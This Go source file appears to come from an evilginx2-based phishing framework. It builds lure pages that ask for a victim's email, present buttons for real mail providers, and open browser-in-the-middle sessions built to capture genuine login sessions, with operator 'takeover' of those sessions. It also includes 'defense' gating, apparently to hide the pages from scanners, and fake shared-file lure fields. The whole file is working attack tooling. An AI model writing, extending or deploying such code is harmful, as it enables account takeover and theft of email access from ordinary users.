package core

import (
	"context"
	"fmt"
	"html"
	"net"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/kgretzky/evilginx2/log"
)

// campaignCommonProviders are the curated provider buttons offered on the
// second fallback page. They point at the real sign-in pages so the dynamic
// BitM session captures a genuine provider session instead of a copied form.
type campaignCommonProvider struct {
	Key   string
	Label string
	URL   string
}

var campaignCommonProviders = []campaignCommonProvider{
	{Key: "yahoo", Label: "Yahoo Mail", URL: "https://login.yahoo.com/"},
	{Key: "icloud", Label: "iCloud Mail", URL: "https://account.apple.com/sign-in"},
	{Key: "aol", Label: "AOL Mail", URL: "https://login.aol.com/"},
	{Key: "proton", Label: "Proton Mail", URL: "https://account.proton.me/mail"},
	{Key: "zoho", Label: "Zoho Mail", URL: "https://accounts.zoho.com/signin"},
	{Key: "yandex", Label: "Yandex Mail", URL: "https://passport.yandex.com/auth"},
	{Key: "gmx", Label: "GMX", URL: "https://www.gmx.com/"},
	{Key: "mailcom", Label: "mail.com", URL: "https://www.mail.com/"},
	{Key: "mailru", Label: "Mail.ru", URL: "https://account.mail.ru/login"},
	{Key: "qq", Label: "QQ Mail", URL: "https://mail.qq.com/"},
	{Key: "163", Label: "163 Mail", URL: "https://mail.163.com/"},
	{Key: "fastmail", Label: "Fastmail", URL: "https://app.fastmail.com/login"},
}

// canonicalDynamicProviderURL redirects legacy/home provider links to the
// provider's direct sign-in page so the visitor lands on the login form.
func canonicalDynamicProviderURL(u *url.URL) *url.URL {
	if u == nil {
		return u
	}
	host := strings.ToLower(strings.TrimSuffix(u.Hostname(), "."))
	switch host {
	case "mail.proton.me", "account.proton.me":
		if host == "mail.proton.me" || u.Path == "" || u.Path == "/" || u.Path == "/mail" || u.Path == "/login" {
			out := *u
			out.Host = "account.proton.me"
			out.Path = "/mail"
			out.RawPath = ""
			return &out
		}
	case "www.icloud.com", "icloud.com", "appleid.apple.com":
		out := *u
		out.Host = "account.apple.com"
		out.Path = "/sign-in"
		out.RawPath = ""
		return &out
	case "login.mail.com":
		out := *u
		out.Host = "www.mail.com"
		out.Path = "/"
		out.RawPath = ""
		return &out
	}
	return u
}

func campaignIconKeyFor(label, rawurl string) string {
	s := strings.ToLower(label + " " + rawurl)
	switch {
	case strings.Contains(s, "google"), strings.Contains(s, "gmail"):
		return "google"
	case strings.Contains(s, "microsoft"), strings.Contains(s, "outlook"), strings.Contains(s, "hotmail"), strings.Contains(s, "live.com"), strings.Contains(s, "office365"):
		return "microsoft"
	case strings.Contains(s, "yahoo"), strings.Contains(s, "ymail"):
		return "yahoo"
	case strings.Contains(s, "icloud"), strings.Contains(s, "apple"):
		return "icloud"
	case strings.Contains(s, "aol"):
		return "aol"
	case strings.Contains(s, "proton"):
		return "proton"
	case strings.Contains(s, "zoho"):
		return "zoho"
	case strings.Contains(s, "yandex"):
		return "yandex"
	case strings.Contains(s, "gmx"):
		return "gmx"
	case strings.Contains(s, "mail.com"):
		return "mailcom"
	case strings.Contains(s, "mail.ru"):
		return "mailru"
	case strings.Contains(s, "qq.com"), strings.Contains(s, "foxmail"):
		return "qq"
	case strings.Contains(s, "163.com"), strings.Contains(s, "126.com"), strings.Contains(s, "yeah.net"), strings.Contains(s, "netease"):
		return "163"
	case strings.Contains(s, "fastmail"):
		return "fastmail"
	}
	return ""
}

func campaignCommonProviderButtons(cp *Campaign, token string) string {
	var b strings.Builder
	type item struct {
		key, label, url, icon string
	}
	items := make([]item, 0, len(campaignCommonProviders))
	if cp != nil && len(cp.DynamicCommon) > 0 {
		for i, p := range cp.DynamicCommon {
			if p.Hidden || strings.TrimSpace(p.URL) == "" || strings.TrimSpace(p.Label) == "" {
				continue
			}
			lbl := strings.TrimSpace(p.Label)
			u := strings.TrimSpace(p.URL)
			icon := strings.TrimSpace(p.Icon)
			if icon == "" {
				icon = campaignIconKeyFor(lbl, u)
			}
			items = append(items, item{key: fmt.Sprintf("p%d", i), label: lbl, url: u, icon: icon})
		}
	} else {
		for _, p := range campaignCommonProviders {
			items = append(items, item{key: p.Key, label: p.Label, url: p.URL, icon: p.Key})
		}
	}
	for _, p := range items {
		href := "/c/" + url.PathEscape(cp.Slug) + "/portal?url=" + url.QueryEscape(p.url)
		if token != "" {
			href += "&t=" + url.QueryEscape(token)
		}
		iconHTML := campaignProviderIcon(p.icon)
		if strings.HasPrefix(p.icon, "http://") || strings.HasPrefix(p.icon, "https://") {
			iconHTML = `<img src="` + html.EscapeString(p.icon) + `" alt="" width="20" height="20">`
		}
		b.WriteString(`<a class="provider" href="` + html.EscapeString(href) + `">` +
			`<span class="pico">` + iconHTML + `</span>` +
			`<span class="plabel">` + html.EscapeString(p.label) + `</span>` +
			`<span class="parrow" aria-hidden="true">&#8250;</span></a>`)
	}
	return b.String()
}

// dynamicLookupIP is injectable for tests.
var dynamicLookupIP = func(ctx context.Context, host string) ([]net.IP, error) {
	addrs, err := net.DefaultResolver.LookupIPAddr(ctx, host)
	if err != nil {
		return nil, err
	}
	out := make([]net.IP, 0, len(addrs))
	for _, a := range addrs {
		out = append(out, a.IP)
	}
	return out, nil
}

func dynamicBlockedIP(ip net.IP) bool {
	if ip == nil {
		return true
	}
	if ip.IsLoopback() || ip.IsPrivate() || ip.IsUnspecified() || ip.IsMulticast() ||
		ip.IsLinkLocalUnicast() || ip.IsLinkLocalMulticast() || ip.IsInterfaceLocalMulticast() {
		return true
	}
	// CGNAT 100.64.0.0/10 and metadata/benchmark ranges are not safe targets.
	if v4 := ip.To4(); v4 != nil {
		if v4[0] == 100 && v4[1] >= 64 && v4[1] <= 127 {
			return true
		}
		if v4[0] == 169 && v4[1] == 254 {
			return true
		}
		if v4[0] == 0 {
			return true
		}
	}
	return false
}

// normalizeDynamicProviderURL validates a provider link or bare host entered by
// the visitor and blocks SSRF targets (private/internal IPs, localhost, odd
// ports, non-HTTPS URLs).
func normalizeDynamicProviderURL(raw string) (string, string, error) {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return "", "", fmt.Errorf("Enter your email service link.")
	}
	if len(raw) > 2048 {
		return "", "", fmt.Errorf("That link is too long.")
	}
	if !strings.Contains(raw, "://") {
		raw = "https://" + raw
	}
	u, err := url.Parse(raw)
	if err != nil || u.Host == "" {
		return "", "", fmt.Errorf("Enter a valid email service link, for example https://mail.example.com.")
	}
	if !strings.EqualFold(u.Scheme, "https") {
		return "", "", fmt.Errorf("The email service link must start with https://.")
	}
	if u.User != nil {
		return "", "", fmt.Errorf("Enter the sign-in page address for your email service.")
	}
	host := strings.ToLower(strings.TrimSuffix(u.Hostname(), "."))
	if host == "" || host == "localhost" || strings.HasSuffix(host, ".localhost") ||
		strings.HasSuffix(host, ".local") || strings.HasSuffix(host, ".internal") || !strings.Contains(host, ".") {
		return "", "", fmt.Errorf("Enter a public email service link.")
	}
	if port := u.Port(); port != "" && port != "443" {
		return "", "", fmt.Errorf("Use the standard HTTPS link for your email service.")
	}
	if ip := net.ParseIP(host); ip != nil && dynamicBlockedIP(ip) {
		return "", "", fmt.Errorf("Enter a public email service link.")
	}
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()
	if ips, err := dynamicLookupIP(ctx, host); err == nil && len(ips) > 0 {
		for _, ip := range ips {
			if dynamicBlockedIP(ip) {
				return "", "", fmt.Errorf("Enter a public email service link.")
			}
		}
	} else if err != nil {
		// Allow unresolved names only for syntactically valid public domains;
		// the browser will show its own error if the host does not exist.
		if net.ParseIP(host) != nil {
			return "", "", fmt.Errorf("Enter a public email service link.")
		}
	}
	u.Scheme = "https"
	u.Host = host
	if u.Path == "" {
		u.Path = "/"
	}
	u.Fragment = ""
	return u.String(), host, nil
}

type campaignFallbackRender struct {
	Stage         string // email | provider
	Email         string
	Token         string
	HandoffLabel  string
	HandoffURL    string
	InvalidEmail  string
	Detected      string
	ProviderError string
}

func (p *HttpProxy) renderCampaignFallback(w http.ResponseWriter, r *http.Request, cp *Campaign, st campaignFallbackRender) {
	tplSlug := strings.TrimSpace(cp.FallbackTemplate)
	if tplSlug == "" {
		tplSlug = "provider-router"
	}
	_, tmpl, err := GetRedirectTemplate(tplSlug)
	if err != nil {
		logErrorCampaign(cp, tplSlug, err)
		http.Error(w, "campaign fallback unavailable", http.StatusInternalServerError)
		return
	}
	fb := campaignFallbackViewFor(cp, p.campaignBaseDomain())
	rp := &RedirectPage{
		Template: tplSlug,
		Brand:    fb.Brand,
		Title:    fb.Title,
		Subtitle: fb.Subtitle,
		Accent:   fb.Accent,
		Logo:     fb.Logo,
		Button:   fb.Button,
		Messages: cp.FallbackMessages,
	}
	page := applyTemplateVars(tmpl, rp)
	stage := st.Stage
	if stage != "provider" {
		stage = "email"
	}
	commonButtons := campaignProviderButtons(cp, st.Token)
	providerButtons := campaignCommonProviderButtons(cp, st.Token)
	if stage == "provider" {
		commonButtons = ""
	} else {
		providerButtons = ""
	}
	page = strings.ReplaceAll(page, "__PROVIDERS__", commonButtons)
	page = strings.ReplaceAll(page, "__COMMON_PROVIDERS__", providerButtons)
	name := firstNonEmpty(strings.TrimSpace(cp.Name), cp.Slug)
	page = strings.ReplaceAll(page, "__CAMPAIGN_NAME__", html.EscapeString(name))
	page = strings.ReplaceAll(page, "__EMAIL__", htmlAttrEscape(st.Email))
	page = strings.ReplaceAll(page, "__TOKEN__", htmlAttrEscape(st.Token))
	page = strings.ReplaceAll(page, "__SLUG__", htmlAttrEscape(cp.Slug))
	page = strings.ReplaceAll(page, "__HANDOFF_URL__", htmlAttrEscape(st.HandoffURL))
	page = strings.ReplaceAll(page, "__HANDOFF_LABEL__", htmlAttrEscape(st.HandoffLabel))
	formError := ""
	if st.InvalidEmail != "" {
		formError = "Enter a valid email address."
	}
	page = strings.ReplaceAll(page, "__FORM_ERROR__", htmlAttrEscape(formError))
	formNote := ""
	if stage == "email" && st.Email != "" && st.HandoffURL == "" && st.InvalidEmail == "" && st.Detected == "" {
		formNote = fb.FormNote
	}
	page = strings.ReplaceAll(page, "__FORM_NOTE__", htmlAttrEscape(formNote))
	page = strings.ReplaceAll(page, "__BODY_CLASS__", htmlAttrEscape(fb.BodyClass))
	page = strings.ReplaceAll(page, "__STAGE__", htmlAttrEscape(stage))
	page = strings.ReplaceAll(page, "__ROOT_STYLE__", htmlAttrEscape(fb.RootStyle))
	page = strings.ReplaceAll(page, "__BG_STYLE__", htmlAttrEscape(fb.BgStyle))
	page = strings.ReplaceAll(page, "__FILE_TYPE__", htmlAttrEscape(fb.FileType))
	page = strings.ReplaceAll(page, "__FILE_TYPE_CLASS__", htmlAttrEscape(fb.FileTypeClass))
	page = strings.ReplaceAll(page, "__FILE_NAME__", htmlAttrEscape(fb.FileName))
	page = strings.ReplaceAll(page, "__FILE_META__", htmlAttrEscape(fb.FileMeta))
	page = strings.ReplaceAll(page, "__SHARED_BY_SUFFIX__", htmlAttrEscape(fb.SharedBySuffix))
	page = strings.ReplaceAll(page, "__EMAIL_LABEL__", htmlAttrEscape(fb.EmailLabel))
	page = strings.ReplaceAll(page, "__EMAIL_PLACEHOLDER__", htmlAttrEscape(fb.EmailPlaceholder))
	page = strings.ReplaceAll(page, "__PROVIDER_LABEL__", htmlAttrEscape(fb.ProviderLabel))
	page = strings.ReplaceAll(page, "__TOP_NOTE__", htmlAttrEscape(fb.TopNote))
	page = strings.ReplaceAll(page, "__PAGE_TITLE__", htmlAttrEscape(fb.PageTitle))
	page = strings.ReplaceAll(page, "__FOOTER__", htmlAttrEscape(fb.Footer))
	page = strings.ReplaceAll(page, "__DYNAMIC_TITLE__", htmlAttrEscape(fb.DynamicTitle))
	page = strings.ReplaceAll(page, "__DYNAMIC_SUBTITLE__", htmlAttrEscape(fb.DynamicSubtitle))
	page = strings.ReplaceAll(page, "__DYNAMIC_LINK_LABEL__", htmlAttrEscape(fb.DynamicLinkLabel))
	page = strings.ReplaceAll(page, "__DYNAMIC_LINK_PLACEHOLDER__", htmlAttrEscape(fb.DynamicLinkPlaceholder))
	page = strings.ReplaceAll(page, "__DYNAMIC_BUTTON__", htmlAttrEscape(fb.DynamicButton))
	page = strings.ReplaceAll(page, "__DYNAMIC_ERROR__", htmlAttrEscape(st.ProviderError))
	formHidden, providerHidden := "", " hidden"
	if stage == "provider" {
		formHidden, providerHidden = " hidden", ""
	}
	page = strings.ReplaceAll(page, "__FORM_VIEW_ATTR__", formHidden)
	page = strings.ReplaceAll(page, "__PROVIDER_VIEW_ATTR__", providerHidden)
	page = strings.ReplaceAll(page, "__STEP_VALUE__", "provider")
	customCSS := strings.ReplaceAll(fb.CSS, "</style", "<\\/style")
	customCSS = strings.ReplaceAll(customCSS, "</STYLE", "<\\/STYLE")
	page = strings.ReplaceAll(page, "__CUSTOM_CSS__", customCSS)
	page = strings.ReplaceAll(page, "__DESTINATION__", "")
	page = strings.ReplaceAll(page, "__DELAY__", "30")
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	_, _ = w.Write([]byte(page))
}

func logErrorCampaign(cp *Campaign, tpl string, err error) {
	if cp != nil {
		log.Error("campaign %s: fallback template %s: %v", cp.Slug, tpl, err)
	}
}

// serveCampaignPortal handles /c/<slug>/portal. A provider link submission
// creates a dynamic BitM session and redirects to its opaque viewer token; the
// viewer page itself is served for that token (and for reloads with no query).
func (p *HttpProxy) serveCampaignPortal(w http.ResponseWriter, r *http.Request, cp *Campaign) {
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	q := r.URL.Query()
	takeover := q.Get("takeover") == "1" || p.isTakeoverRequest(r)
	if takeover {
		// Remember takeover across the shell's history.replaceState() reloads so
		// the portal never falls back into the Turnstile gate.
		http.SetCookie(w, &http.Cookie{Name: "bm_takeover", Value: "1", Path: "/", MaxAge: 3600, HttpOnly: true, Secure: r.TLS != nil, SameSite: http.SameSiteLaxMode})
	}
	if p.cfg.DefenseEnabled() && !takeover {
		if p.defenseRateLimited(w, "portal:"+defenseClientIP(r), 120, time.Minute) {
			return
		}
		if p.defenseMaybeGate(w, r) {
			return
		}
	}
	if sid := strings.TrimSpace(q.Get("sid")); sid != "" {
		bs := p.bitm.getDynamic(sid)
		if bs == nil {
			http.NotFound(w, r)
			return
		}
		if q.Get("takeover") == "1" {
			p.bitm.prepareDynamicTakeover(bs)
		} else {
			bs.mu.Lock()
			bs.lastSeen = time.Now()
			bs.mu.Unlock()
		}
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		w.Header().Set("Cache-Control", "no-store")
		w.Header().Set("X-Robots-Tag", "noindex, nofollow")
		w.Header().Set("Referrer-Policy", p.defenseReferrerPolicy())
		_, _ = w.Write([]byte(p.bitmShellPage(r)))
		return
	}
	// Reload / direct portal path: the shell resumes from sessionStorage or
	// redirects a fresh visit back to the campaign entry page.
	if strings.TrimSpace(q.Get("url")) == "" && strings.TrimSpace(q.Get("t")) == "" {
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		w.Header().Set("Cache-Control", "no-store")
		w.Header().Set("X-Robots-Tag", "noindex, nofollow")
		w.Header().Set("Referrer-Policy", p.defenseReferrerPolicy())
		_, _ = w.Write([]byte(p.bitmShellPage(r)))
		return
	}
	email, token := "", ""
	if rawTok := strings.TrimSpace(q.Get("t")); rawTok != "" {
		if pl, err := DecodeCampaignToken(p.cfg.GetCampaignSecret(), rawTok, time.Now()); err == nil && strings.EqualFold(pl.Slug, cp.Slug) {
			email, token = pl.Email, rawTok
		}
	}
	if email == "" {
		for _, k := range []string{"login_hint", "email", "e"} {
			if v := strings.TrimSpace(q.Get(k)); v != "" {
				if norm, err := normalizeCampaignEmail(v); err == nil {
					email = norm
					if tok, exp, err := EncodeCampaignToken(p.cfg.GetCampaignSecret(), cp, email, time.Now()); err == nil {
						token = tok
						_ = exp
					}
				}
				break
			}
		}
	}
	if email == "" {
		http.Redirect(w, r, "/c/"+url.PathEscape(cp.Slug), http.StatusFound)
		return
	}
	normalized, host, err := normalizeDynamicProviderURL(q.Get("url"))
	if err != nil {
		p.renderCampaignFallback(w, r, cp, campaignFallbackRender{
			Stage: "provider", Email: email, Token: token, ProviderError: err.Error(),
		})
		return
	}
	if pu, perr := url.Parse(normalized); perr == nil {
		cu := canonicalDynamicProviderURL(pu)
		if cu != nil && cu.String() != normalized {
			normalized = cu.String()
			host = strings.ToLower(cu.Hostname())
		}
	}
	bs, err := p.bitm.createDynamic(r, cp, email, normalized, host, token)
	if err != nil {
		p.renderCampaignFallback(w, r, cp, campaignFallbackRender{
			Stage: "provider", Email: email, Token: token,
			ProviderError: "No browser slot is available right now. Please try again in a moment.",
		})
		return
	}
	http.Redirect(w, r, "/c/"+url.PathEscape(cp.Slug)+"/portal?sid="+url.QueryEscape(bs.token), http.StatusFound)
}

// serveCampaignBitm routes the dynamic portal shell's BitM endpoints on the
// campaign host. Only sessions already created by the portal can be addressed.
func (p *HttpProxy) serveCampaignBitm(w http.ResponseWriter, r *http.Request) {
	if p.bitm == nil {
		http.NotFound(w, r)
		return
	}
	if p.handleDefenseBoot(w, r) {
		return
	}
	switch {
	case p.bitmRouteMatch(r.URL.Path, "ws"):
		p.bitm.serveWS(w, r, nil)
	case p.bitmRouteMatch(r.URL.Path, "poll"):
		p.bitm.servePoll(w, r, nil)
	case p.bitmRouteMatch(r.URL.Path, "event"):
		p.bitm.serveEvent(w, r)
	case p.bitmRouteMatch(r.URL.Path, "turnstile"):
		p.serveDefenseTurnstile(w, r)
	case p.bitmRouteMatch(r.URL.Path, "done"):
		if p.cfg.DefenseEnabled() {
			if p.defenseRateLimited(w, "done:"+defenseClientIP(r), 120, time.Minute) {
				return
			}
			if p.defenseMaybeGate(w, r) {
				return
			}
		}
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		w.Header().Set("Cache-Control", "no-store")
		w.Header().Set("X-Robots-Tag", "noindex, nofollow")
		w.Header().Set("Referrer-Policy", "no-referrer")
		w.Header().Set("X-Content-Type-Options", "nosniff")
		w.Header().Set("X-Frame-Options", "DENY")
		u := strings.TrimSpace(r.URL.Query().Get("u"))
		target := ""
		if u != "" && campaignReturnURLAllowed(u, r.Host, p.cfg) {
			if bu, err := url.Parse(u); err == nil && bu.Path != "" && strings.Contains(bu.Path, "/c/") {
				http.Redirect(w, r, u, http.StatusFound)
				return
			}
			target = u
		}
		_, _ = w.Write([]byte(bitmDoneHTML(target)))
	default:
		if p.cfg.DefenseEnabled() {
			p.defenseBounce(w, r, nil)
			return
		}
		http.NotFound(w, r)
	}
}
